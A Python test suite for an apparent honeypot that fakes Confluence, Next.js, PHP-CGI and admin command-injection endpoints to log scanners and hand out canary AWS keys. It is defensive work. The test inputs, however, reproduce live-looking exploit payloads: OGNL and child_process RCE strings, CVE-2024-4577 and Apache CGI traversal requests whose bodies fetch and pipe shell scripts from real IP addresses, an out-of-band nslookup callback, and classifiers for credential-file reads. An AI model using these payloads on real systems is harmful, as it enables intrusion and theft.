    resp = await flux_client.get(
        "/index.action"
        "?redirect:${%23a%3d(new%20java.lang.ProcessBuilder("
        "new%20java.lang.String[]{'sh'%2c'-c'%2c'id'}))"
        ".start()%2c%23b%3d%23a.getInputStream()%2c%23c"
        "%3d%40org.apache.commons.io.IOUtils%40toString(%23b)}",
        headers={"X-Forwarded-For": "203.0.113.74", "Host": "struts.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Confluence" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "confluence-ognl-probe"
    assert entry["confluencePath"] == "/index.action"
    assert entry["confluenceHasOgnl"] is True
    assert "confluencePayloadPreview" in entry
    assert "ProcessBuilder" in entry["confluencePayloadPreview"]


async def test_dispatch_confluence_createpage_post_extracts_body_callback(flux_client):
    body_bytes = (
        b'queryString=${@org.apache.commons.io.IOUtils@toString('
        b'@java.lang.Runtime@getRuntime().exec("nslookup tag42.interact.sh"))}'
    )
    resp = await flux_client.post(
        "/pages/createpage-entervariables.action",
        data=body_bytes,
        headers={
            "X-Forwarded-For": "203.0.113.73",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "confluence-ognl-probe"
    assert entry["confluenceMethod"] == "POST"
    assert entry["confluenceHasOgnl"] is True
    assert entry["confluenceOastCallback"] == "tag42.interact.sh"


async def test_dispatch_confluence_user_dark_features_returns_json(flux_client):
    resp = await flux_client.get(
        "/users/user-dark-features",
        headers={"X-Forwarded-For": "203.0.113.74"},
    )
    assert resp.status == 200
    payload = await resp.json()
    assert payload == {"siteFeatures": [], "userFeatures": []}

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "confluence-dark-features"


async def test_dispatch_confluence_editor_preload_returns_html(flux_client):
    resp = await flux_client.get(
        "/templates/editor-preload-container",
        headers={"X-Forwarded-For": "203.0.113.75"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "editor-preload-container" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "confluence-editor-preload"


async def test_dispatch_confluence_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "CONFLUENCE_ENABLED", False)
    resp = await flux_client.get(
        "/pages/createpage-entervariables.action",
        headers={"X-Forwarded-For": "203.0.113.76"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Fake Next.js SSJS-injection probe responder ---


def test_nextjs_enabled_by_default():
    assert tbenv.NEXTJS_ENABLED


def test_nextjs_default_paths_cover_observed_probes():
    for path in (
        "/api/endpoint",
        "/api/test",
        "/api/[[...slug]]",
        "/_next/data/abc123/page.json",
        "/_next/data/abc123/index.json",
        "/_next/data/abc123/home.json",
        "/_next/static/chunks/pages/index-deadbeef.js",
        "/api/v2/about",   # Next.js API catch-all + matches Ubiquiti UniFi probes too
    ):
        assert tbenv.is_nextjs_path(path), f"expected match: {path}"


def test_nextjs_path_non_match():
    for path in (
        "/",
        "/index.html",
        "/.env",
        "/wp-login.php",
        # `/static/` without `_next/` prefix is generic, not Next.js.
        "/static/main.js",
    ):
        assert not tbenv.is_nextjs_path(path), f"unexpected match: {path}"


def test_nextjs_devmode_paths_route_to_handler():
    """Dev-mode internal endpoints (`/__nextjs_*`) only get probed by
    Next.js-aware scanners, so route them all to the trap. Trailing
    slashes and `/__nextjs_action/<sub>` shapes still match."""
    for path in (
        "/__nextjs_action",
        "/__nextjs_action/",
        "/__nextjs_action/foo",
        "/__nextjs_launch-editor",
        "/__nextjs_error_overlay",
        "/__nextjs_original-stack-frame",
        "/__nextjs_stack_frame",
    ):
        assert tbenv.is_nextjs_path(path), f"expected match: {path}"


def test_nextjs_url_encoded_slash_bypass_still_matches():
    """Some scanners prepend URL-encoded slashes as a path-normalization
    bypass. `/%2f__nextjs_action`, `/%252f__nextjs_action%2f`, etc.
    should still route to the trap."""
    for path in (
        "/%2f__nextjs_action",
        "/%2f__nextjs_action/",
        "/%252f__nextjs_action",
        "/%252f__nextjs_action%2f",  # trailing %2f stays in path, fine
        "/%2f__nextjs_launch-editor",
        "/%252f__nextjs_error_overlay",
    ):
        assert tbenv.is_nextjs_path(path), f"expected match: {path}"


def test_nextjs_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "NEXTJS_ENABLED", False)
    assert not tbenv.is_nextjs_path("/_next/data/abc/page.json")
    assert not tbenv.is_nextjs_path("/api/endpoint")
    assert not tbenv.is_nextjs_path("/__nextjs_action")


def test_nextjs_normalize_path_strips_encoded_slashes():
    assert tbenv._nextjs_normalize_path("/__nextjs_action") == "/__nextjs_action"
    assert tbenv._nextjs_normalize_path("/%2f__nextjs_action") == "/__nextjs_action"
    assert tbenv._nextjs_normalize_path("/%252f__nextjs_action") == "/__nextjs_action"
    # Double-stacked encoded slashes also strip.
    assert (
        tbenv._nextjs_normalize_path("/%2f%2f__nextjs_action")
        == "/__nextjs_action"
    )
    # Encoded slash NOT at the start should be preserved (the renderer
    # wants to see exactly what the scanner sent).
    assert (
        tbenv._nextjs_normalize_path("/__nextjs_action%2fsub")
        == "/__nextjs_action%2fsub"
    )


@pytest.mark.parametrize("raw,want", [
    # Baseline — no traversal, no change.
    ("/", "/"),
    ("", "/"),
    ("/.aws/credentials", "/.aws/credentials"),
    ("/.well-known/security.txt", "/.well-known/security.txt"),
    ("/.git/config", "/.git/config"),
    ("/blog/.git/config", "/blog/.git/config"),
    ("/x.php", "/x.php"),
    # Slash collapse — pre-existing behaviour, must stay correct.
    ("//foo//bar", "/foo/bar"),
    # Standard `..` traversal: `/files/../wp-config.php` → `/wp-config.php`.
    # Scanner dictionaries walk this shape against parsers that don't
    # canonicalise before dispatch.
    ("/files/../wp-config.php", "/wp-config.php"),
    ("/foo/./bar", "/foo/bar"),
    ("/foo/../bar", "/bar"),
    ("/..", "/"),
    ("/../wp-config.php", "/wp-config.php"),
    # No-slash traversal-bypass: `<seg>..` is treated as a traversal
    # token by some buggy parsers (Apache/PHP register_globals era).
    # Repaired to `<seg>/..` then collapsed.
    ("/assets../wp-config.php", "/wp-config.php"),
    ("/assets../../wp-config.php", "/wp-config.php"),
    ("/files../wp-config.php", "/wp-config.php"),
    ("/files../../wp-config.php", "/wp-config.php"),
    # The `/static../proc/self/environ` shape the env-hunter family
    # walks alongside `.env` — must land on the proc-environ handler.
    ("/static../environ", "/environ"),
    ("/static../proc/self/environ", "/proc/self/environ"),
    # URL-encoded `..` (`%2e%2e`) gets unquoted first, then normalized.
    ("/%2e%2e/wp-config.php", "/wp-config.php"),
    ("/files/%2e%2e/wp-config.php", "/wp-config.php"),
    # Double-encoded `%252e%252e` — the `%` itself is encoded. Targets
    # parsers that only single-decode; the loop in normalize_path peels
    # layers until stable so `/%252e%252e/wp-config.php` lands on the
    # same handler as the plain `..` form. Observed in the wild from
    # cred-scanner clusters that rotate their TLS stack and start
    # double-encoding to evade single-decode normalization.
    ("/%252e%252e/wp-config.php", "/wp-config.php"),
    ("/%25252e%25252e/wp-config.php", "/wp-config.php"),
    ("/%252e%252e/proc/self/environ", "/proc/self/environ"),
    # Trailing `..` collapses to root or parent.
    ("/foo/bar/..", "/foo"),
    # Legit filenames with trailing dots (not followed by `/`) MUST NOT
    # be repaired — `foo..` is a valid Unix filename, not a traversal.
    ("/foo..", "/foo.."),
    ("/foo./", "/foo./"),
])
def test_normalize_path_resolves_traversal(raw, want):
    assert tbenv.normalize_path(raw) == want


def test_normalize_path_traversal_lands_on_canary_trap():
    """End-to-end: a traversal-bypass request for wp-config / proc-environ
    must resolve to the canonical path AND match the existing
    canary-trap dispatch dict. Otherwise the normalize_path fix is dead
    code at the dispatch layer."""
    for raw in (
        "/files/../wp-config.php",
        "/assets../wp-config.php",
        "/assets../../wp-config.php",
        "/files../wp-config.php",
    ):
        canonical = tbenv.normalize_path(raw)
        assert canonical == "/wp-config.php"
        assert canonical.lower() in tbenv._TRAP_BY_PATH, raw
    for raw in (
        "/static../environ",
        "/static../proc/self/environ",
        "/%2e%2e/proc/1/environ",
        # Double-encoded variants land on the same trap dict.
        "/%252e%252e/proc/self/environ",
        "/%25252e%25252e/proc/self/environ",
    ):
        canonical = tbenv.normalize_path(raw)
        assert canonical.lower() in tbenv._TRAP_BY_PATH, raw


def test_nextjs_extract_devmode_query_picks_interesting_keys():
    qs = "file=/etc/passwd&line=42&junk=ignored"
    extracted = tbenv._nextjs_extract_devmode_query(qs)
    assert extracted == {"file": "/etc/passwd", "line": "42"}
    assert tbenv._nextjs_extract_devmode_query("") is None
    assert tbenv._nextjs_extract_devmode_query("junk=x&blah=y") is None


def test_nextjs_decode_cmd_param_base64():
    payload = (
        "(function(){try{var cmd=\"echo VULN_TEST\";"
        "var r=require('child_process').execSync(cmd).toString();"
        "return r;}catch(e){return 'ERROR';}})()"
    )
    encoded = base64.b64encode(payload.encode()).decode()
    decoded = tbenv._nextjs_decode_cmd_param(f"cmd={encoded}")
    assert "var cmd=\"echo VULN_TEST\"" in decoded
    assert "child_process" in decoded


def test_nextjs_decode_cmd_param_url_safe_base64_no_padding():
    payload = "var cmd = 'echo HELLO'; require('child_process')"
    raw = base64.urlsafe_b64encode(payload.encode()).decode().rstrip("=")
    decoded = tbenv._nextjs_decode_cmd_param(f"cmd={raw}")
    assert "echo HELLO" in decoded


def test_nextjs_decode_cmd_param_falls_back_to_plaintext():
    # Plain `?cmd=id` (not base64) — return as-is so it still gets logged.
    decoded = tbenv._nextjs_decode_cmd_param("cmd=id")
    assert decoded.strip() in {"id", base64.b64decode("id==", validate=False).decode("utf-8", errors="replace")}


def test_nextjs_decode_cmd_param_absent():
    assert tbenv._nextjs_decode_cmd_param("") == ""
    assert tbenv._nextjs_decode_cmd_param("foo=bar") == ""


def test_nextjs_has_ssjs():
    assert tbenv._nextjs_has_ssjs(
        "(function(){var r = require('child_process').execSync('id');})()",
    )
    # The `child-process` (with hyphen) form observed in real probes —
    # not a real Node module but still a probe fingerprint.
    assert tbenv._nextjs_has_ssjs("require('child-process')")
    assert not tbenv._nextjs_has_ssjs("")
    assert not tbenv._nextjs_has_ssjs("plain text, no js eval here")


def test_nextjs_extract_cmd_literal():
    payload = (
        "(function(){try{var cmd = \"echo VULN_TEST\";"
        "var r=require('child_process').execSync(cmd);}})()"
    )
    assert tbenv._nextjs_extract_cmd_literal(payload) == "echo VULN_TEST"
    # Single quotes also supported.
    assert tbenv._nextjs_extract_cmd_literal("var cmd = 'id'") == "id"
    assert tbenv._nextjs_extract_cmd_literal("no cmd here") == ""


def test_nextjs_simulate_command_echo_token():
    assert tbenv._nextjs_simulate_command("echo VULN_TEST") == "VULN_TEST\n"
    assert tbenv._nextjs_simulate_command("echo \"hello world\"") == "hello world\n"


def test_nextjs_simulate_command_unsafe_falls_back_to_error():
    # Anything other than a literal echo of a printable-ASCII token
    # falls back to the scanner's own catch-block sentinel.
    assert tbenv._nextjs_simulate_command("id") == "ERROR"
    assert tbenv._nextjs_simulate_command("cat /etc/passwd | nc x y") == "ERROR"
    assert tbenv._nextjs_simulate_command("") == "ERROR"
    # Non-printable / shell-meta should not be reflected even after `echo `.
    assert tbenv._nextjs_simulate_command("echo $(id)") == "ERROR"
    assert tbenv._nextjs_simulate_command("echo `id`") == "ERROR"


def test_render_nextjs_page_data_shape():
    payload = json.loads(tbenv.render_nextjs_page_data("/_next/data/abc/page.json"))
    assert "pageProps" in payload
    assert payload.get("__N_SSG") is True


def test_render_nextjs_static_chunk_shape():
    body = tbenv.render_nextjs_static_chunk()
    assert b"webpackChunk" in body


async def test_dispatch_nextjs_data_route_returns_pageprops_json(flux_client):
    resp = await flux_client.get(
        "/_next/data/buildId123/index.json",
        headers={"X-Forwarded-For": "203.0.113.81"},
    )
    assert resp.status == 200
    payload = await resp.json()
    assert "pageProps" in payload
    assert resp.headers.get("X-Powered-By") == "Next.js"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-page-data"
    assert entry["nextjsHasSsjs"] is False


async def test_dispatch_nextjs_ssjs_probe_reflects_echo_simulation(flux_client):
    # The exact payload shape observed in the wild.
    payload = (
        "(function(){\n"
        "    try {\n"
        "        var cmd = \"echo VULN_TEST\";\n"
        "        var result = require('child-process').execSync(cmd).toString();\n"
        "        return result;\n"
        "    } catch (err) {\n"
        "        return 'ERROR';\n"
        "    }\n"
        "})()"
    )
    encoded = base64.b64encode(payload.encode()).decode()
    resp = await flux_client.get(
        f"/api/endpoint?cmd={encoded}",
        headers={"X-Forwarded-For": "203.0.113.82"},
    )
    assert resp.status == 200
    text = await resp.text()
    # Reflecting the `echo VULN_TEST` literal back is what makes the
    # scanner believe it has a working SSJS RCE — invites a follow-up
    # exploitation payload that we capture in the next request.
    assert text == "VULN_TEST\n"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-ssjs-probe"
    assert entry["nextjsHasSsjs"] is True
    assert entry["nextjsCmdLiteral"] == "echo VULN_TEST"
    assert "child-process" in entry["nextjsCmdDecoded"]


async def test_dispatch_nextjs_ssjs_unrecognised_cmd_returns_error_sentinel(flux_client):
    payload = (
        "(function(){var cmd=\"id\";"
        "require('child_process').execSync(cmd);})()"
    )
    encoded = base64.b64encode(payload.encode()).decode()
    resp = await flux_client.get(
        f"/_next/data/buildId/page.json?cmd={encoded}",
        headers={"X-Forwarded-For": "203.0.113.83"},
    )
    assert resp.status == 200
    text = await resp.text()
    # Anything other than a literal `echo <safe>` falls back to the
    # scanner's own catch-block sentinel — tells the scanner SSJS
    # evaluation works but the require failed.
    assert text == "ERROR"

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-ssjs-probe"
    assert entry["nextjsCmdLiteral"] == "id"


async def test_dispatch_nextjs_static_chunk_returns_js(flux_client):
    resp = await flux_client.get(
        "/_next/static/chunks/pages/index-1234.js",
        headers={"X-Forwarded-For": "203.0.113.84"},
    )
    assert resp.status == 200
    body = await resp.text()
    assert "webpackChunk" in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-static-chunk"


async def test_dispatch_nextjs_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "NEXTJS_ENABLED", False)
    resp = await flux_client.get(
        "/_next/data/buildId/page.json",
        headers={"X-Forwarded-For": "203.0.113.85"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


async def test_dispatch_nextjs_server_action_get_returns_empty_rsc(flux_client):
    resp = await flux_client.get(
        "/__nextjs_action",
        headers={"X-Forwarded-For": "203.0.113.86"},
    )
    assert resp.status == 200
    assert (await resp.read()) == b""
    assert resp.headers.get("Content-Type", "").startswith("text/x-component")
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-server-action"


async def test_dispatch_nextjs_server_action_post_logs_body(flux_client):
    body = b"0:{\"action\":\"runShell\",\"args\":[\"id\"]}\n"
    resp = await flux_client.post(
        "/__nextjs_action/",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.87",
            "Content-Type": "text/x-component",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-server-action"
    assert "runShell" in entry["bodyPreview"]


async def test_dispatch_nextjs_launch_editor_returns_opened_true(flux_client):
    resp = await flux_client.get(
        "/__nextjs_launch-editor?file=/etc/passwd&line=1",
        headers={"X-Forwarded-For": "203.0.113.88"},
    )
    assert resp.status == 200
    payload = await resp.json()
    assert payload == {"opened": True}
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-launch-editor"
    assert entry["nextjsDevModeQuery"] == {"file": "/etc/passwd", "line": "1"}


async def test_dispatch_nextjs_error_overlay_returns_html(flux_client):
    resp = await flux_client.get(
        "/__nextjs_error_overlay",
        headers={"X-Forwarded-For": "203.0.113.89"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "data-nextjs-dialog" in text
    assert "TypeError" in text
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-error-overlay"


async def test_dispatch_nextjs_url_encoded_slash_bypass_routes_to_action(flux_client):
    # Scanner probes `/%2f__nextjs_action` as a path-normalization
    # bypass — must still reach the trap.
    resp = await flux_client.get(
        "/%2f__nextjs_action",
        headers={"X-Forwarded-For": "203.0.113.90"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-server-action"


async def test_dispatch_nextjs_unknown_devmode_path_uses_other_tag(flux_client):
    resp = await flux_client.get(
        "/__nextjs_some_new_endpoint",
        headers={"X-Forwarded-For": "203.0.113.91"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "nextjs-devmode-other"


# --- Cmd-injection trap (/admin/config?cmd=, /printenv, /cgi-bin/printenv) ---


def test_cmd_injection_enabled_by_default():
    assert tbenv.CMD_INJECTION_ENABLED


def test_cmd_injection_default_paths_cover_observed_family():
    for path in (
        "/admin/config",
        "/admin/config.php",
        "/printenv",
        "/cgi-bin/printenv",
        "/cgi-bin/test-cgi",
    ):
        assert tbenv.is_cmd_injection_path(path), f"expected match: {path}"


def test_cmd_injection_path_non_match():
    for path in ["/", "/admin", "/admin/", "/admin/config.php.bak", "/printenv.php", "/etc/printenv"]:
        assert not tbenv.is_cmd_injection_path(path), f"unexpected match: {path}"


def test_cmd_injection_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", False)
    assert not tbenv.is_cmd_injection_path("/admin/config")
    assert not tbenv.is_cmd_injection_path("/printenv")


def test_classify_cmd_injection_command_creds():
    for cmd in (
        "cat /root/.aws/credentials",
        "cat ~/.aws/credentials",
        "cat /home/ubuntu/.aws/credentials",
        "  cat   /root/.aws/credentials  ",
    ):
        assert tbenv.classify_cmd_injection_command(cmd) == "creds-aws", cmd


def test_classify_cmd_injection_command_aws_config():
    assert tbenv.classify_cmd_injection_command("cat /root/.aws/config") == "creds-aws-config"


def test_classify_cmd_injection_command_passwd_env_id_uname():
    assert tbenv.classify_cmd_injection_command("cat /etc/passwd") == "passwd"
    assert tbenv.classify_cmd_injection_command("cat /etc/shadow") == "passwd"
    assert tbenv.classify_cmd_injection_command("printenv") == "env"
    assert tbenv.classify_cmd_injection_command("env") == "env"
    assert tbenv.classify_cmd_injection_command("id") == "id"
    assert tbenv.classify_cmd_injection_command("whoami") == "whoami"
    assert tbenv.classify_cmd_injection_command("uname -a") == "uname"
    assert tbenv.classify_cmd_injection_command("uname") == "uname"
    assert tbenv.classify_cmd_injection_command("hostname") == "hostname"
    assert tbenv.classify_cmd_injection_command("pwd") == "pwd"
    assert tbenv.classify_cmd_injection_command("ls -la") == "ls"


def test_classify_cmd_injection_command_unknown():
    assert tbenv.classify_cmd_injection_command("rm -rf /") == "unknown"
    assert tbenv.classify_cmd_injection_command("nonsense") == "unknown"
    assert tbenv.classify_cmd_injection_command("") == ""


def test_extract_cmd_injection_command_prefers_query_then_form():
    src, key, cmd = tbenv.extract_cmd_injection_command(
        {"cmd": ["whoami"]}, {"cmd": ["id"]},
    )
    assert (src, key, cmd) == ("query", "cmd", "whoami")
    src, key, cmd = tbenv.extract_cmd_injection_command(
        {}, {"command": ["whoami"]},
    )
    assert (src, key, cmd) == ("form", "command", "whoami")
    src, key, cmd = tbenv.extract_cmd_injection_command({}, {})
    assert (src, key, cmd) == ("", "", "")


def test_render_printenv_dump_embeds_aws_canary():
    body = tbenv.render_printenv_dump(FAKE_TRACEBIT, host="victim.example").decode("utf-8")
    assert "AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body
    assert "HOSTNAME=victim.example" in body
    # Per-hit unique synthetic DB password — must not be a fixed literal.
    body2 = tbenv.render_printenv_dump(FAKE_TRACEBIT, host="victim.example").decode("utf-8")
    pw1 = next(line for line in body.split("\n") if line.startswith("DATABASE_URL="))
    pw2 = next(line for line in body2.split("\n") if line.startswith("DATABASE_URL="))
    assert pw1 != pw2, "DATABASE_URL must contain a per-hit-unique password"


def test_render_printenv_dump_sanitises_host_header():
    """An attacker-controlled Host can't smuggle newlines/control chars or
    `=` (which would forge a fake env line) into the dump."""
    body = tbenv.render_printenv_dump(
        FAKE_TRACEBIT, host="victim.example\nINJECTED=yes",
    ).decode("utf-8")
    # The newline and `=` are stripped — the leftover chars get appended to
    # the hostname token but can't break out of the line.
    hostname_lines = [ln for ln in body.split("\n") if ln.startswith("HOSTNAME=")]
    assert len(hostname_lines) == 1, f"hostname must be one line: {hostname_lines}"
    # Two lines named SERVER_NAME and HOSTNAME — both share the sanitized host.
    server_name_lines = [ln for ln in body.split("\n") if ln.startswith("SERVER_NAME=")]
    assert len(server_name_lines) == 1
    # No control character survived.
    assert "\n" not in hostname_lines[0]


async def test_dispatch_admin_config_no_cmd_returns_landing(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    resp = await flux_client.get(
        "/admin/config",
        headers={"X-Forwarded-For": "203.0.113.80"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Admin Configuration" in text
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "cmd-injection-probe"
    assert entries[-1]["cmd"] == ""
    assert entries[-1]["cmdFamily"] == ""


async def test_dispatch_admin_config_cmd_creds_issues_canary(flux_client, monkeypatch):
    """cat /root/.aws/credentials → AWS canary in the response body, logged
    as cmd-injection-creds-leak with cmdFamily=creds-aws."""
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/admin/config?cmd=cat%20/root/.aws/credentials",
        headers={"X-Forwarded-For": "203.0.113.81"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"AKIAFAKEEXAMPLE01" in body, body
    assert b"aws_secret_access_key" in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-creds-leak"
    assert entry["cmdFamily"] == "creds-aws"
    assert entry["cmdSource"] == "query"
    assert entry["cmdKey"] == "cmd"
    assert entry["canaryStatus"] == "issued"


async def test_dispatch_admin_config_cmd_passwd_returns_static(flux_client, monkeypatch):
    """Non-credential commands return static fake output and do NOT mint a
    Tracebit canary."""
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    # No API_KEY needed — no canary is issued for /etc/passwd.
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get(
        "/admin/config?cmd=cat%20/etc/passwd",
        headers={"X-Forwarded-For": "203.0.113.82"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"root:x:0:0:root" in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-command"
    assert entry["cmdFamily"] == "passwd"


async def test_dispatch_admin_config_cmd_id_uses_simulate(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    resp = await flux_client.get(
        "/admin/config?cmd=id",
        headers={"X-Forwarded-For": "203.0.113.83"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"uid=33(www-data)" in body


async def test_dispatch_admin_config_php_cmd_id_uses_same_handler(flux_client, monkeypatch):
    """The current log pass found scanners using the PHP-suffixed variant
    of the same exposed admin-config shape."""
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    resp = await flux_client.get(
        "/admin/config.php?cmd=id",
        headers={"X-Forwarded-For": "203.0.113.89"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"uid=33(www-data)" in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-command"
    assert entry["cmdInjectionPath"] == "/admin/config.php"


async def test_dispatch_printenv_always_issues_canary(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/printenv",
        headers={"X-Forwarded-For": "203.0.113.84"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert b"AWS_SECRET_ACCESS_KEY=" in body
    assert b"AKIAFAKEEXAMPLE01" in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-printenv"
    assert entry["cmdFamily"] == "env"


async def test_dispatch_cgi_bin_printenv_routes_through_handler(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.get(
        "/cgi-bin/printenv",
        headers={"X-Forwarded-For": "203.0.113.85"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-printenv"


async def test_dispatch_admin_config_form_post_extracts_cmd(flux_client, monkeypatch):
    """POST with form-encoded body should also surface the cmd value."""
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    resp = await flux_client.post(
        "/admin/config",
        data="cmd=whoami",
        headers={
            "X-Forwarded-For": "203.0.113.86",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["cmdSource"] == "form"
    assert entry["cmd"] == "whoami"


async def test_dispatch_cmd_injection_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", False)
    resp = await flux_client.get("/admin/config?cmd=id", headers={"X-Forwarded-For": "203.0.113.87"})
    assert resp.status == 404
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "not-handled"


async def test_cmd_injection_canary_failure_falls_back_to_static(flux_client, monkeypatch):
    """If Tracebit issuance fails for a creds-aws cmd, log it but still 200
    with an empty body (no canary leaked, no 502 to tip off the scanner)."""
    monkeypatch.setattr(tbenv, "CMD_INJECTION_ENABLED", True)
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")

    async def _failed(*_a, **_kw):
        return None

    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _failed)
    resp = await flux_client.get(
        "/admin/config?cmd=cat%20/root/.aws/credentials",
        headers={"X-Forwarded-For": "203.0.113.88"},
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["canaryStatus"] == "issue-failed"
    assert entry["cmdFamily"] == "creds-aws"


async def test_dispatch_phpunit_eval_get_body_returns_probe_hash(flux_client):
    payload = b'<?php echo(md5("Hello PHPUnit"));'
    resp = await flux_client.request(
        "GET",
        "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        data=payload,
        headers={"X-Forwarded-For": "203.0.113.90"},
    )
    assert resp.status == 200
    body = await resp.text()
    assert body == hashlib.md5(b"Hello PHPUnit").hexdigest() + "\n"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "phpunit-eval-stdin"
    assert entry["bodyBytesRead"] == len(payload)
    assert entry["bodySha256"] == hashlib.sha256(payload).hexdigest()
    assert entry["bodyPreview"].startswith("<?php echo")


async def test_dispatch_php_cgi_rce_decodes_body_command(flux_client):
    command = b"(wget -qO- https://46.151.182.82/sh || curl -sk https://46.151.182.82/sh) | sh"
    encoded = base64.b64encode(command).decode("ascii")
    payload = (
        '<?php shell_exec(base64_decode("%s")); '
        'echo(md5("Hello CVE-2024-4577")); ?>'
    ) % encoded
    resp = await flux_client.post(
        "/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input",
        data=payload,
        headers={"X-Forwarded-For": "203.0.113.91"},
    )
    assert resp.status == 200
    assert await resp.text() == hashlib.md5(b"Hello CVE-2024-4577").hexdigest() + "\n"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-php-cgi-rce"
    assert entry["cmdSource"] == "body"
    assert entry["cmdKey"] == "php://input"
    assert "46.151.182.82" in entry["decodedCommand"]


async def test_dispatch_apache_cgi_shell_body_logs_stdin_command(flux_client):
    payload = b"(wget --no-check-certificate -qO- https://204.76.203.196/sh || curl -sk https://204.76.203.196/sh) | sh -s apache.selfrep"
    resp = await flux_client.post(
        "/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh",
        data=payload,
        headers={"X-Forwarded-For": "203.0.113.92"},
    )
    assert resp.status == 200
    assert await resp.read() == b""
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cmd-injection-apache-cgi-shell"
    assert entry["cmdSource"] == "body"
    assert entry["cmdKey"] == "stdin"
    assert "204.76.203.196" in entry["cmd"]


# --- PHP-CGI bare-path liveness probe ---


@pytest.mark.parametrize("path", [
    "/cgi-bin/php",
    "/cgi-bin/php-cgi",
    "/cgi-bin/php.cgi",
    "/cgi-bin/php5",
    "/cgi-bin/php5-cgi",
    "/cgi-bin/php5.cgi",
    "/cgi-bin/php7",
    "/cgi-bin/php7-cgi",
    "/cgi-bin/php7.cgi",
    "/cgi-bin/php8",
    "/cgi-bin/php8-cgi",
    "/cgi-bin/php8.cgi",
    "/cgi-bin/",
    "/cgi-bin",
    "/CGI-BIN/PHP",  # case-insensitive
])
def test_php_cgi_liveness_path_matches(path):
    assert tbenv.is_php_cgi_liveness_path(path), f"expected liveness match: {path}"


@pytest.mark.parametrize("path", [
    # Paths the exploit/cmd-injection handlers own — must not be
    # claimed by the liveness handler so the existing trap chain
